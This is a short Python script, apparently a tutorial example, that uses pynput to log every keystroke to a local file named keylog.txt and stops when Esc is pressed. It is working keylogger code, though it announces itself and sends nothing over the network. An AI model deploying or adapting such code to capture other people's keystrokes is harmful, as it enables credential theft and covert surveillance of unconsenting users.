from pynput import keyboard

def on_press(key):
    try:
        # Try to print the character (like 'a', 'b', '1')
        with open("keylog.txt", "a") as f:
            f.write(key.char)
    except AttributeError:
        # Handle special keys (like space, enter, shift)
        # We save them in brackets [ENTER] to make logs readable
        with open("keylog.txt", "a") as f:
            if key == keyboard.Key.space:
                f.write(' ')
            elif key == keyboard.Key.enter:
                f.write('\n')
            else:
                f.write(f' [{key}] ')

def on_release(key):
    # Stop the listener if the 'Esc' key is pressed
    if key == keyboard.Key.esc:
        return False

# Setup the listener
print("Keylogger started... Press 'Esc' to stop.")
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()